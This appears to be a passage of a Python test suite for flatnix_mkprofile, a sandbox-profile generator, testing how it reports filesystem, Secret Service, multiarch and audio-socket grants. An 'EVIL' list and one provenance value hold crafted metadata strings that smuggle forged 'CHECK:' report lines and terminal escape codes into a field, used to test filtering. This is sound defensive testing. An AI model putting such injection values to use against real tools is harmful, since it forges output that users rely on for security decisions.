        # the plain broad-grant NOTE stays
        self.assertIn("NOTE: write access to your home (home)", out)
        # a host grant from any layer counts, once
        out = self.lines(broadGrants=["host"], hostGrants=["host", "host-root:ro"], **binary)
        self.assertIn("with broad grants: host host-root:ro.", out)
        # mixed values name the binary ones
        out = self.lines(
            broadGrants=["home"],
            provenance="binary",
            sourceProvenance=["fromSource", "binaryBytecode"],
        )
        self.assertIn("NOTE: binary app (binaryBytecode) with broad grants: home.", out)

    def test_no_note(self):
        binary = {"provenance": "binary", "sourceProvenance": ["binaryNativeCode"]}
        # no broad grant
        self.assertNotIn("binary app", self.lines(broadGrants=[], hostGrants=[], **binary))
        # built from source, or unknown: no NOTE, whatever it is granted
        for kind in ("source", "unknown"):
            out = self.lines(broadGrants=["home"], hostGrants=["host"], provenance=kind)
            self.assertNotIn("binary app", out)
        # not sandboxed by flatnix: no sandbox to speak of
        out = self.lines(broadGrants=["home"], passthrough="excluded", **binary)
        self.assertNotIn("binary app", out)

    def test_legend(self):
        from flatnix_mkprofile.cli import REPORT_LEGEND

        self.assertTrue(any("provenance=binary" in x for x in REPORT_LEGEND))

    # Package metadata the package controls: nixpkgs only checks the type of
    # meta.sourceProvenance with config.checkMeta, so any string can reach
    # the spec, or an older manifest. Only the lib.sourceTypes short names
    # are kept; text that is not one never reaches the report (a forged
    # app line or CHECK, terminal control characters).
    EVIL = ["binaryNativeCode", "x\n    CHECK: fake", "\x1b[2J\rfromSource", 3]

    def test_spec_values_filtered(self):
        p, g = DisplayPolicyLayer.plan(self)
        p.pkg["sourceProvenance"] = list(self.EVIL)
        self.assertEqual(p.group_source_provenance(g), ["binaryNativeCode", "", "", ""])
        p.pkg["sourceProvenance"] = ["fromSource", "fromSource\n"]
        self.assertEqual(p.group_source_provenance(g), ["fromSource", ""])
        from flatnix_mkprofile.wrap import source_provenance

        self.assertEqual(source_provenance(p.group_source_provenance(g)), "unknown")

    def test_report_never_prints_package_text(self):
        # an older or hand-made manifest with unfiltered values
        out = self.lines(
            broadGrants=["home"],
            provenance="binary\n    CHECK: grant --filesystem=host",
            sourceProvenance=self.EVIL,
        )
        self.assertNotIn("CHECK: fake", out)
        self.assertNotIn("CHECK: grant", out)
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\r", out)
        self.assertIn("provenance=unknown", out)
        out = self.lines(broadGrants=["home"], provenance="binary", sourceProvenance=self.EVIL)
        self.assertIn(self.NOTE, out)
        self.assertNotIn("CHECK: fake", out)
        self.assertNotIn("\x1b", out)


class HostGrants(unittest.TestCase):
    """build_permissions: grants of host or host-root that survive every
    layer (`hostGrants`), whichever layer added them, and the report's
    CHECK for them; writable whole-home grants get a NOTE of their own
    (security-tradeoffs.md 6.2)."""

    def build(self, filesystems=None, overrides=None):
        from types import SimpleNamespace

        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if filesystems is not None:
            g.res = {"matched": True, "confirmed": True, "method": "flathub"}
            entry = {"context": {"filesystems": filesystems}}
            p.db = SimpleNamespace(entry=lambda _id: entry, arch="x86_64")
        p.build_permissions(g)
        return g

    def test_host_grants_any_layer(self):
        g = self.build(["host", "home:ro"])
        self.assertEqual(g.host_grants, ["host"])
        self.assertEqual(g.broad_grants, ["host", "home:ro"])
        g = self.build(["host:ro"])
        self.assertEqual(g.host_grants, ["host:ro"])
        # narrowed away by the user
        g = self.build(["host"], overrides={"fake": {"permissions": ["--nofilesystem=host"]}})
        self.assertEqual(g.host_grants, [])
        # added by the user, read-only included
        g = self.build(overrides={"fake": {"permissions": ["--filesystem=host-root:ro"]}})
        self.assertEqual(g.host_grants, ["host-root:ro"])
        self.assertEqual(g.broad_grants, [])
        g = self.build(["home", "host-os"])
        self.assertEqual(g.host_grants, [])

    def test_escape_grants_kept(self):
        # security-tradeoffs.md 4.3: of the Flathub entry, in the mode and
        # as far as they survive the overrides. The profile keeps them
        lutris = "~/.var/app/net.lutris.Lutris/data/lutris"
        g = self.build([lutris + ":create", "~/.kube", "~/.wine:ro", "xdg-music"])
        self.assertEqual(sorted(g.escape_grants_kept), ["~/.kube", lutris + ":create"])
        self.assertEqual(g.dropped, [])
        self.assertEqual(g.broad_grants, [])
        perms = ["--nofilesystem=" + lutris, "--filesystem=~/.kube:ro", "--filesystem=~/.aws"]
        g = self.build([lutris, "~/.kube"], overrides={"fake": {"permissions": perms}})
        self.assertEqual(g.escape_grants_kept, [])
        # one the configuration added has its own line (userHomeGrants)
        self.assertEqual([x["grant"] for x in g.user_home_grants], ["~/.aws"])

    def test_escape_grants_kept_report(self):
        from flatnix_mkprofile.cli import GROUP_KEYS

        self.assertIn("escapeGrantsKept", GROUP_KEYS)
        grants = ["~/.var/app/net.lutris.Lutris/data/lutris:create", "~/.kube"]
        out = self.lines(escapeGrantsKept=grants)
        self.assertEqual(out.count("NOTE: "), 1, out)
        self.assertIn("NOTE: write access to files of other programs (" + " ".join(grants), out)
        # advice that also fits Lutris, Heroic and Bottles
        self.assertIn("a game launcher needs xdg-data/umu for its runtime", out)
        self.assertNotIn("CHECK", out)
        for g in ({}, {"escapeGrantsKept": []}):
            self.assertNotIn("other programs", self.lines(**g))
        self.assertNotIn(
            "other programs", self.lines(escapeGrantsKept=grants, passthrough="excluded")
        )

    def lines(self, **g):
        from flatnix_mkprofile.cli import _row_lines

        g = {"appId": "org.example.Fake", "method": "flathub", "source": "flathub"} | g
        r = {"package": "fake-1.0", "pname": "fake", "decision": "wrapped", "reason": None}
        return "\n".join(_row_lines(r | {"groups": [g]}))

    def test_report(self):
        check = (
            "CHECK: not meaningfully sandboxed: host reaches the raw session bus and the"
            " compositor, PipeWire and PulseAudio sockets in your runtime directory, even"
            " read-only"
        )
        out = self.lines(broadGrants=["host", "home:ro"], hostGrants=["host"])
        self.assertIn(check, out)
        self.assertNotIn("broad Flathub filesystem grant: host", out)
        # home:ro keeps the plain NOTE
        self.assertIn("NOTE: broad Flathub filesystem grant: home:ro.", out)
        out = self.lines(broadGrants=["host:ro"], hostGrants=["host:ro"])
        self.assertIn("CHECK: not meaningfully sandboxed: host:ro reaches the raw session bus", out)
        self.assertNotIn("NOTE: broad Flathub", out)
        # from the user's layer: no broad grant, still the CHECK
        out = self.lines(hostGrants=["host-root:ro"])
        self.assertIn("CHECK: not meaningfully sandboxed: host-root:ro reaches", out)
        # writable home, configuration or data directory: a NOTE that
        # reads differently from the read-only one
        out = self.lines(broadGrants=["home", "xdg-config"], hostGrants=[])
        self.assertIn(
            "NOTE: write access to your home (home xdg-config): can run code outside the"
            " sandbox (as under Flatpak)",
            out,
        )
        self.assertNotIn("not meaningfully sandboxed", out)
        self.assertNotIn("NOTE: broad Flathub filesystem grant", out)
        out = self.lines(broadGrants=["home:ro"], hostGrants=[])
        self.assertNotIn("write access", out)
        self.assertNotIn("CHECK: not meaningfully", out)
        # an unwrapped group has no sandbox
        out = self.lines(broadGrants=["host"], hostGrants=["host"], passthrough="excluded")
        self.assertNotIn("not meaningfully sandboxed", out)
        # a manifest without hostGrants (an older one): the host grants
        # among broadGrants still get the CHECK, not silence
        out = self.lines(broadGrants=["host", "home:ro"])
        self.assertIn(check, out)
        self.assertIn("NOTE: broad Flathub filesystem grant: home:ro.", out)

    def test_report_user_added(self):
        # a host grant the configuration added: one CHECK, not the writable
        # home and runtime-directory lines as well; the others stay
        opt = "apps.fake.permissions"
        out = self.lines(
            hostGrants=["host"],
            userHomeGrants=[{"grant": "host", "option": opt}, {"grant": "~/x", "option": opt}],
            runtimeDirGrants=[
                {"grant": "host", "option": opt},
                {"grant": "xdg-run/example:ro", "option": opt},
            ],
        )
        self.assertEqual(out.count("CHECK: not meaningfully sandboxed: host reaches"), 1, out)
        self.assertIn("NOTE: writable home grant added by apps.fake.permissions (~/x):", out)
        self.assertIn(
            "NOTE: runtime-directory grant added by apps.fake.permissions (xdg-run/example:ro):",
            out,
        )
        out = self.lines(
            hostGrants=["host-root:ro"],
            runtimeDirGrants=[{"grant": "host-root:ro", "option": opt}],
        )
        self.assertIn("CHECK: not meaningfully sandboxed: host-root:ro reaches", out)
        self.assertNotIn("runtime-directory grant", out)
        # the fix names both ways: drop the grant you added, or revoke
        # Flathub's
        self.assertIn(
            "remove it from apps.fake.permissions if you added it there, else add"
            " --nofilesystem=host-root there",
            out,
        )


class SecretService(unittest.TestCase):
    """Grants of the Secret Service (org.freedesktop.secrets) and KWallet:
    an app that may talk to them can read every secret in an unlocked
    collection, not only its own (as under Flatpak). The manifest records
    them (`secretService`) and the report says so in a NOTE
    (security-tradeoffs.md 4.18)."""

    def build(self, session_bus=None, overrides=None):
        from types import SimpleNamespace

        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if session_bus is not None:
            g.res = {"matched": True, "confirmed": True, "method": "flathub"}
            entry = {"context": {}, "sessionBus": session_bus}
            p.db = SimpleNamespace(entry=lambda _id: entry, arch="x86_64")
        g.ctx = p.build_permissions(g)[4]
        return p, g

    def test_grants(self):
        from flatnix_mkprofile.context import secret_service_grants

        self.assertEqual(
            secret_service_grants(
                {
                    "org.freedesktop.secrets": "talk",
                    "org.kde.kwalletd6": "talk",
                    "org.freedesktop.Notifications": "talk",
                    "org.kde.kwalletd5": "see",
                }
            ),
            ["org.freedesktop.secrets=talk", "org.kde.kwalletd6=talk"],
        )
        for n in ("secrets", "kwalletd", "kwalletd5", "kwalletd6"):
            n = ("org.freedesktop." if n == "secrets" else "org.kde.") + n
            self.assertEqual(secret_service_grants({n: "talk"}), [n + "=talk"])
        # a wildcard that covers one counts; one that does not, not
        self.assertEqual(
            secret_service_grants(
                {"org.freedesktop.*": "talk", "org.kde.StatusNotifierItem-2-1": "own"}
            ),
            ["org.freedesktop.*=talk"],
        )
        self.assertEqual(secret_service_grants({"org.freedesktop.secretsX": "talk"}), [])
        self.assertEqual(secret_service_grants({}), [])

    def test_flathub_grant_kept_and_recorded(self):
        p, g = self.build({"org.freedesktop.secrets": "talk"})
        self.assertEqual(g.ctx.session_bus.get("org.freedesktop.secrets"), "talk")
        self.assertEqual(p.secret_service(g), ["org.freedesktop.secrets=talk"])
        # revoked by the configuration: gone
        p, g = self.build(
            {"org.freedesktop.secrets": "talk"},
            overrides={"fake": {"permissions": ["--no-talk-name=org.freedesktop.secrets"]}},
        )
        self.assertEqual(p.secret_service(g), [])
        # added by the configuration: recorded as well
        p, g = self.build(
            overrides={"fake": {"permissions": ["--talk-name=org.freedesktop.secrets"]}}
        )
        self.assertEqual(p.secret_service(g), ["org.freedesktop.secrets=talk"])

    def lines(self, **g):
        from flatnix_mkprofile.cli import GROUP_KEYS, _row_lines

        self.assertIn("secretService", GROUP_KEYS)
        g = {"appId": "org.example.Fake", "method": "flathub", "source": "flathub"} | g
        r = {"package": "fake-1.0", "pname": "fake", "decision": "wrapped", "reason": None}
        return "\n".join(_row_lines(r | {"groups": [g]}))

    def test_report(self):
        out = self.lines(secretService=["org.freedesktop.secrets=talk"])
        self.assertIn(
            "NOTE: Secret Service access (org.freedesktop.secrets=talk): can read every"
            " password stored in your unlocked keyrings, not only its own (as under Flatpak)",
            out,
        )
        self.assertIn("--no-talk-name=org.freedesktop.secrets", out)
        self.assertIn("security-tradeoffs.md 4.18", out)
        self.assertNotIn("CHECK: Secret", out)
        # KWallet: the same line, its own name to revoke
        out = self.lines(secretService=["org.kde.kwalletd6=talk"])
        self.assertIn("NOTE: Secret Service access (org.kde.kwalletd6=talk)", out)
        self.assertIn("--no-talk-name=org.kde.kwalletd6", out)
        # owning it: the app is the keyring other apps store in
        out = self.lines(secretService=["org.freedesktop.secrets=own"])
        self.assertIn("NOTE: provides the Secret Service (org.freedesktop.secrets=own)", out)
        for off in (
            {},
            {"secretService": []},
            {"secretService": ["org.freedesktop.secrets=talk"], "passthrough": "excluded"},
        ):
            self.assertNotIn("Secret Service", self.lines(**off))


class MultiarchGrants(unittest.TestCase):
    """build_permissions: the layers that turn the multiarch seccomp filter
    on (a matched Flathub entry, nix-overrides, an FHS multi-arch root,
    apps.<name>.permissions) are named in the group's `multiarch`, and the
    report says CHECK whenever the filter is on (seccomp/README.md: socket
    families are then not filtered), not only for FHS roots."""

    APP = "org.example.Multi"

    def build(self, features=None, overrides=None, fhs=False, nix_ov=None, matched=True):
        from flatnix_mkprofile.wrap import SELF

        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        g.app_id = self.APP
        g.owners = {SELF}
        if matched:
            g.res = {"matched": True, "confirmed": True, "method": "metainfo"}
            entry = {"context": {"shared": ["ipc"], "features": list(features or [])}}
            p.db = type("DB", (), {"arch": "x86_64", "entry": lambda _s, _a: entry})()
        if nix_ov:
            p.nix_overrides = {self.APP: nix_ov}
        if fhs:
            p.fhs = FM.FhsMode({"multiArch": True}, p.pkg)
        _source, layers, perms, _env, _ctx = p.build_permissions(g)
        return g, layers, perms["context"].get("features") or []

    def test_flathub_entry(self):
        g, _layers, feats = self.build(["multiarch"])
        self.assertEqual(feats, ["multiarch"])
        self.assertEqual(g.multiarch_from, ["flathub:" + self.APP])

    def test_flathub_conditional(self):
        g, _l, feats = self.build(["if:multiarch:true"])
        self.assertEqual(feats, ["if:multiarch:true"])
        self.assertEqual(g.multiarch_from, ["flathub:" + self.APP])

    def test_disallowed_by_user(self):
        g, layers, feats = self.build(
            ["multiarch"], overrides={"fake": {"permissions": ["--disallow=multiarch"]}}
        )
        self.assertEqual(feats, [])
        self.assertIn("module:apps.fake", layers)
        self.assertEqual(g.multiarch_from, [])
        # also against the FHS root's grant
        g, _l, feats = self.build(
            ["multiarch"], fhs=True, overrides={"fake": {"permissions": ["--disallow=multiarch"]}}
        )
        self.assertEqual((feats, g.multiarch_from), ([], []))

    def test_fhs_and_flathub(self):
        from flatnix_mkprofile.fhsmode import FHS_MULTIARCH_LAYER

        g, layers, _f = self.build(["multiarch"], fhs=True)
        self.assertIn(FHS_MULTIARCH_LAYER, layers)
        self.assertEqual(g.multiarch_from, ["flathub:" + self.APP, FHS_MULTIARCH_LAYER])
        # the FHS root alone (an unmatched package)
        g, _l, _f = self.build(fhs=True, matched=False)
        self.assertEqual(g.multiarch_from, [FHS_MULTIARCH_LAYER])

    def test_user_grant(self):
        g, _l, feats = self.build(
            matched=False, overrides={"fake": {"permissions": ["--allow=multiarch"]}}
        )
        self.assertEqual(feats, ["multiarch"])
        self.assertEqual(g.multiarch_from, ["apps.fake.permissions"])
        # a withdrawn grant is not named once granted again later
        g, _l, _f = self.build(
            ["multiarch"],
            overrides={
                "org.example.Multi": {"permissions": ["--disallow=multiarch"]},
                "fake": {"permissions": ["--allow=multiarch"]},
            },
        )
        self.assertEqual(g.multiarch_from, ["apps.fake.permissions"])

    def test_nix_overrides(self):
        g, _l, _f = self.build(matched=False, nix_ov=["--allow=multiarch"])
        self.assertEqual(g.multiarch_from, ["nix-overrides:" + self.APP])

    def test_single_arch(self):
        # a Flathub entry without the feature, and the strict profile
        for kw in ({"features": ["devel"]}, {"matched": False}):
            g, _l, feats = self.build(**kw)
            self.assertNotIn("multiarch", feats)
            self.assertEqual(g.multiarch_from, [])

    def test_report_check(self):
        from flatnix_mkprofile.cli import _row_lines, multiarch_check
        from flatnix_mkprofile.fhsmode import FHS_MULTIARCH_LAYER

        g = {"appId": self.APP, "method": "metainfo", "source": "flathub"}
        r = {"package": "multi-1.0", "pname": "multi", "decision": "wrapped", "reason": None}

        def text(**kw):
            return "\n".join(_row_lines(r | {"groups": [g | kw]}))

        # granted by Flathub (or the configuration): as under Flatpak, a NOTE
        flathub = {"from": ["flathub:" + self.APP]}
        line = multiarch_check(g | {"multiarch": flathub})
        self.assertTrue(
            line.startswith(
                "NOTE: the multiarch seccomp filter is on (granted by: flathub:"
                + self.APP
                + ", 32-bit syscalls allowed, socket families NOT filtered: AF_ALG,"
            ),
            line,
        )
        self.assertIn('"--disallow=multiarch" ] if no 32-bit program runs', line)
        self.assertIn(line.replace("apps.<name>.", "apps.multi."), text(multiarch=flathub))
        self.assertNotIn("FHS multi-arch root", line)
        # off, passthrough: no CHECK
        for kw in ({}, {"multiarch": None}, {"multiarch": {"from": []}}):
            self.assertNotIn("multiarch seccomp filter", text(**kw))
        self.assertNotIn(
            "multiarch seccomp filter", text(multiarch=flathub, passthrough="excluded")
        )
        # an FHS root keeps its wording and names every layer, once per group
        both = {"from": ["flathub:" + self.APP, FHS_MULTIARCH_LAYER]}
        out = text(multiarch=both, fhs={"multiarchFilter": True})
        self.assertIn(
            "CHECK: FHS multi-arch root. The multiarch seccomp filter is on (granted by:"
            f" flathub:{self.APP}, {FHS_MULTIARCH_LAYER},",
            out,
        )
        self.assertEqual(out.count("multiarch seccomp filter is on"), 1)


class AudioPlaybackOnlyLayer(unittest.TestCase):
    """build_permissions: with apps.<name>.audio = "playback-only", the
    nix-audio:playback-only layer withholds the session's sound server
    sockets that lower layers grant, and a grant that still reaches the
    server after every layer is a build error (docs/configuration.md,
    "Audio: playback only"; docs/security-tradeoffs.md 6.7)."""

    FLATHUB = {
        "arches": ["x86_64", "aarch64"],
        "context": {
            "devices": ["all"],
            "filesystems": ["xdg-download", "xdg-run/pipewire-0:ro", "xdg-run/pulse/native"],
            "sockets": ["pulseaudio", "wayland"],
        },
    }

    def build(self, audio, overrides=None, entry=None):
        from types import SimpleNamespace

        overrides = dict(overrides or {})
        if audio is not None:
            overrides["fake"] = dict(overrides.get("fake") or {}, audio=audio)
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if entry is not None:
            # a confirmed match: an unconfirmed one withholds the
            # identity-gated grants first (docs/security-tradeoffs.md 4.11)
            g.res = {"matched": True, "confirmed": True, "method": "flathub"}
            p.db = SimpleNamespace(entry=lambda _id: entry, arch="x86_64")
        _source, layers, perms, _env, ctx = p.build_permissions(g)
        return g, layers, perms["context"], ctx

    def test_flathub_grants_withheld(self):
        from flatnix_mkprofile.wrap import AUDIO_PLAYBACK_LAYER

        g, layers, pctx, ctx = self.build("playback-only", entry=self.FLATHUB)
        for fs in ("xdg-run/pipewire-0", "xdg-run/pulse/native"):
            self.assertEqual(ctx.filesystems[fs], C.MODE_NONE)
            self.assertIn("!" + fs, pctx["filesystems"])
        self.assertEqual(layers, ["flathub:org.example.Fake", AUDIO_PLAYBACK_LAYER])
        # the socket and devices=all stay in the profile: the launcher binds
        # the playback-only server's socket and masks /dev/snd
        self.assertIn("pulseaudio", pctx["sockets"])
        self.assertIn("all", pctx["devices"])
        reasons = {d["value"]: d["reason"] for d in g.dropped if d["kind"] == "filesystem"}
        self.assertIn("playback-only", reasons["xdg-run/pipewire-0"])

    def test_full_unchanged(self):
        _g0, layers0, pctx0, _ = self.build("full", entry=self.FLATHUB)
        self.assertEqual(layers0, ["flathub:org.example.Fake"])
        self.assertIn("xdg-run/pipewire-0:ro", pctx0["filesystems"])

    def test_no_grant_no_layer(self):
        entry = {"arches": ["x86_64"], "context": {"sockets": ["pulseaudio"]}}
        _g0, layers0, pctx0, _ = self.build("full", entry=entry)
        _g, layers, pctx, _ = self.build("playback-only", entry=entry)
        self.assertEqual(layers, layers0)
        self.assertEqual(pctx, pctx0)

    def test_grants_that_reach_the_server_are_refused(self):
        from flatnix_mkprofile.wrap import BuildError

        # (xdg-run, /run/user/<uid> and /run themselves are refused for
        # every app: they hold flatnix's instance state)
        for fs in (
            "host",
            "host-root:ro",
            "/run/pulse/native",
            "/var/run/pulse",
        ):
            with self.subTest(fs=fs):
                entry = {"arches": ["x86_64"], "context": {"filesystems": [fs]}}
                with self.assertRaises(BuildError) as cm:
                    self.build("playback-only", entry=entry)
                self.assertIn("playback-only", str(cm.exception))
                # unchanged without the option
                self.build("full", entry=entry)
        # a grant the user adds back after the withholding layer
        with self.assertRaises(BuildError):
            self.build(
                "playback-only",
                entry=self.FLATHUB,
                overrides={"fake": {"permissions": ["--filesystem=xdg-run/pipewire-0"]}},
            )
        # removed by the user: builds
        self.build(
            "playback-only",
            entry={"arches": ["x86_64"], "context": {"filesystems": ["host"]}},
            overrides={"fake": {"permissions": ["--nofilesystem=host"]}},
        )

    def test_sound_server_fs(self):
        from flatnix_mkprofile.wrap import Plan

        for fs in (
            "host",
            "host-root",
            "xdg-run",
            "xdg-run/pulse",
            "xdg-run/pulse/native",
            "xdg-run/pipewire-0",
            "xdg-run/pipewire-0-manager",
            "xdg-run/flatnix-pulse-playback",
            "/run/user/1000/pulse",
            "/var/run/user/1000/pipewire-0",
            "/run",
            "/run/user",
            "/run/pulse",
        ):
            self.assertTrue(Plan.sound_server_fs(fs), fs)
        for fs in (
            "home",
            "xdg-run/speech-dispatcher",
            "xdg-run/pipewirex",
            "xdg-run/gvfsd",
            "/run/udev",
            "/run/pulseaudio-other",
            "xdg-download",
        ):
            self.assertFalse(Plan.sound_server_fs(fs), fs)


class UsernsPipewireLayer(unittest.TestCase):
    """build_permissions: with apps.<name>.allowUserNamespaces, the
    nix-userns:pipewire layer withholds the PipeWire sockets that the
    Flathub and nix-overrides layers grant (docs/apps.md, "Firefox-based
    browsers"); apps.<name>.permissions can grant them again."""

    FLATHUB = {
        "arches": ["x86_64", "aarch64"],
        "context": {
            "filesystems": ["xdg-download", "xdg-run/pipewire-0:ro"],
            "sockets": ["pulseaudio", "wayland"],
        },
    }

    def build(self, userns, overrides=None, entry=None, nix_ov=None):
        from types import SimpleNamespace

        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        if entry is not None:
            g.res = {"matched": True, "confirmed": True, "method": "flathub"}
            p.db = SimpleNamespace(entry=lambda _id: entry, arch="x86_64")
        if nix_ov is not None:
            p.nix_overrides = {g.app_id: nix_ov}
        g.userns = userns
        _source, layers, perms, _env, ctx = p.build_permissions(g)
        return g, layers, perms["context"], ctx

    def test_flathub_grant_withheld(self):
        from flatnix_mkprofile.wrap import USERNS_PIPEWIRE_LAYER, Plan

        g, layers, pctx, ctx = self.build(True, entry=self.FLATHUB)
        # a read-only bind does not stop connect(): withheld as well
        self.assertEqual(ctx.filesystems["xdg-run/pipewire-0"], C.MODE_NONE)
        self.assertIn("!xdg-run/pipewire-0", pctx["filesystems"])
        self.assertNotIn("!xdg-run/pipewire-0-manager", pctx["filesystems"])
        self.assertEqual(layers, ["flathub:org.example.Fake", USERNS_PIPEWIRE_LAYER])
        self.assertEqual(g.userns_withheld, ["xdg-run/pipewire-0"])
        # what stays reachable is listed for the report's CHECK
        self.assertEqual(
            Plan.userns_identity_grants({"permissions": {"context": pctx}}),
            ["pulseaudio", "wayland"],
        )

    def test_without_user_namespaces_unchanged(self):
        g, layers, pctx, ctx = self.build(False, entry=self.FLATHUB)
        self.assertEqual(ctx.filesystems["xdg-run/pipewire-0"], C.MODE_RO)
        self.assertIn("xdg-run/pipewire-0:ro", pctx["filesystems"])
        self.assertEqual(layers, ["flathub:org.example.Fake"])
        self.assertEqual(g.userns_withheld, [])

    def test_no_grant_no_layer(self):
        # nothing grants a PipeWire socket: the profile stays as it was, also
        # when a lower layer has revoked the socket already
        pulse = {"arches": ["x86_64"], "context": {"sockets": ["pulseaudio"]}}
        gone = ["--nofilesystem=xdg-run/pipewire-0"]
        for entry, nix_ov in ((None, None), (pulse, None), (self.FLATHUB, gone)):
            _g0, layers0, pctx0, _ = self.build(False, entry=entry, nix_ov=nix_ov)
            g, layers, pctx, _ = self.build(True, entry=entry, nix_ov=nix_ov)
            self.assertEqual(layers, layers0)
            self.assertEqual(pctx, pctx0)
            self.assertEqual(g.userns_withheld, [])

    def test_nix_overrides_and_manager_socket(self):
        from flatnix_mkprofile.wrap import USERNS_PIPEWIRE_LAYER

        g, layers, pctx, ctx = self.build(
            True,
            nix_ov=[
                "--filesystem=xdg-run/pipewire-0-manager",
                "--filesystem=xdg-run/pipewire-0:create",
            ],
        )
        self.assertEqual(
            layers, ["strict", "nix-overrides:org.example.Fake", USERNS_PIPEWIRE_LAYER]
        )
        self.assertEqual(g.userns_withheld, ["xdg-run/pipewire-0", "xdg-run/pipewire-0-manager"])
        for fs in g.userns_withheld:
            self.assertEqual(ctx.filesystems[fs], C.MODE_NONE)
            self.assertIn("!" + fs, pctx["filesystems"])

    def test_user_regrant_wins(self):
        from flatnix_mkprofile.wrap import USERNS_PIPEWIRE_LAYER, Plan

        g, layers, pctx, ctx = self.build(
            True,
            entry=self.FLATHUB,
            overrides={"fake": {"permissions": ["--filesystem=xdg-run/pipewire-0"]}},
        )
        # the user's layer merges after the withholding one
        self.assertEqual(
            layers,
            ["flathub:org.example.Fake", USERNS_PIPEWIRE_LAYER, "module:apps.fake"],
        )
        self.assertEqual(ctx.filesystems["xdg-run/pipewire-0"], C.MODE_RW)
        self.assertIn("xdg-run/pipewire-0", pctx["filesystems"])
        # no NOTE, and the identity CHECK lists the socket again
        self.assertEqual(g.userns_withheld, [])
        self.assertEqual(
            Plan.userns_identity_grants({"permissions": {"context": pctx}}),
            ["pulseaudio", "wayland", "xdg-run/pipewire-0"],
        )

    def test_any_pipewire_socket_grant_withheld(self):
        # generic path patterns: every PipeWire socket in the runtime
        # directory, as xdg-run/... or /run/user/<uid>/..., in any mode
        from flatnix_mkprofile.wrap import USERNS_PIPEWIRE_LAYER

        for fs, key in (
            ("xdg-run/pipewire-0", "xdg-run/pipewire-0"),
            ("xdg-run/pipewire-0:ro", "xdg-run/pipewire-0"),
            ("xdg-run/pipewire-0-manager", "xdg-run/pipewire-0-manager"),
            ("xdg-run/pipewire-0-manager:ro", "xdg-run/pipewire-0-manager"),
            ("xdg-run/pipewire-1:create", "xdg-run/pipewire-1"),
            ("/run/user/1000/pipewire-0", "/run/user/1000/pipewire-0"),
            ("/run/user/1000/pipewire-0-manager:ro", "/run/user/1000/pipewire-0-manager"),
            ("/var/run/user/1000/pipewire-0", "/var/run/user/1000/pipewire-0"),
        ):
            with self.subTest(fs=fs):
                entry = {"arches": ["x86_64"], "context": {"filesystems": [fs]}}
                g, layers, pctx, ctx = self.build(True, entry=entry)
                self.assertEqual(ctx.filesystems[key], C.MODE_NONE)
                self.assertIn("!" + key, pctx["filesystems"])
                self.assertEqual(layers, ["flathub:org.example.Fake", USERNS_PIPEWIRE_LAYER])
                self.assertEqual(g.userns_withheld, [key])
                self.assertIn(key, [d["value"] for d in g.dropped if d["kind"] == "filesystem"])

    def test_other_runtime_paths_and_pulseaudio_kept(self):
        # the PulseAudio socket (sound) and other paths stay: no layer
        keep = [
            "xdg-run/pulse/native",
            "xdg-run/pulse:ro",
            "xdg-run/pipewirex",
            "xdg-run/speech-dispatcher:ro",
            "xdg-run/pipewire-0/sub",
            "/run/user/1000/pulse/native",
            "/run/udev:ro",
        ]
        entry = {
            "arches": ["x86_64"],
            "context": {"filesystems": keep, "sockets": ["pulseaudio", "wayland"]},
        }
        _g0, layers0, pctx0, _ = self.build(False, entry=entry)
        g, layers, pctx, _ = self.build(True, entry=entry)
        self.assertEqual(layers, layers0)
        self.assertEqual(pctx, pctx0)
        self.assertIn("pulseaudio", pctx["sockets"])
        self.assertEqual(g.userns_withheld, [])

    def test_dropped_records_withheld(self):
        g, _layers, _pctx, _ctx = self.build(True, entry=self.FLATHUB)
        withheld = [d for d in g.dropped if d["value"] == "xdg-run/pipewire-0"]
        self.assertEqual(len(withheld), 1)
        self.assertEqual(withheld[0]["kind"], "filesystem")
        self.assertIn("allowUserNamespaces", withheld[0]["reason"])
        # granted back: nothing withheld, nothing recorded
        g, _layers, _pctx, _ctx = self.build(
            True,
            entry=self.FLATHUB,
            overrides={"fake": {"permissions": ["--filesystem=xdg-run/pipewire-0:ro"]}},
        )
        self.assertEqual([d for d in g.dropped if "allowUserNamespaces" in d["reason"]], [])

    def test_layer_after_engine_layers(self):
        # after the zypak/electron layer, before the apps.<name> ones
        from types import SimpleNamespace

        from flatnix_mkprofile.wrap import USERNS_PIPEWIRE_LAYER

        p, g = DisplayPolicyLayer.plan(
            self, overrides={"fake": {"permissions": ["--socket=pulseaudio"]}}
        )
        g.res = {"matched": True, "confirmed": True, "method": "flathub"}
        p.db = SimpleNamespace(entry=lambda _id: self.FLATHUB, arch="x86_64")
        g.inner = ("electron", "closure", None, "disabled")
        g.userns = True
        _source, layers, _perms, _env, _ctx = p.build_permissions(g)
        self.assertEqual(
            layers,
            [
                "flathub:org.example.Fake",
                "nix-electron:closure",
                USERNS_PIPEWIRE_LAYER,
                "module:apps.fake",
            ],
        )

    def test_passthrough_untouched(self):
        from types import SimpleNamespace

        p, g = DisplayPolicyLayer.plan(self)
        g.res = {"matched": True, "confirmed": True, "method": "flathub"}
        p.db = SimpleNamespace(entry=lambda _id: self.FLATHUB, arch="x86_64")
        g.userns = True
        g.passthrough = "disabled"
        _source, layers, _perms, _env, ctx = p.build_permissions(g)
        self.assertEqual(layers, ["flathub:org.example.Fake"])
        self.assertEqual(ctx.filesystems["xdg-run/pipewire-0"], C.MODE_RO)
        self.assertEqual(g.userns_withheld, [])

    def test_report_note(self):
        from flatnix_mkprofile.cli import _row_lines

        def text(**g):
            r = {
                "package": "app-1",
                "pname": "app",
                "decision": "wrapped",
                "reason": None,
                "groups": [{"appId": "org.x.A", "method": "flathub", "source": "flathub", **g}],
            }
            return "\n".join(_row_lines(r, None))

        note = (
            "NOTE: direct PipeWire socket withheld because of allowUserNamespaces"
            " (xdg-run/pipewire-0). Grant it again in apps.app.permissions"
        )
        self.assertIn(
            note,
            text(userNamespaces=True, userNamespacesWithheld=["xdg-run/pipewire-0"]),
        )
        self.assertNotIn("withheld because", text(userNamespaces=True))
        self.assertNotIn("withheld because", text(userNamespaces=True, userNamespacesWithheld=[]))


class KeyFileAndExec(unittest.TestCase):
    def test_roundtrip_and_edit(self):
        text = (
            "# head\n[Desktop Entry]\nName=Foo\nName[de]=Fuh\nExec=foo %U\nMimeType=a/b;\n"
            "\n[Desktop Action x]\nExec=foo -x\n"
        )
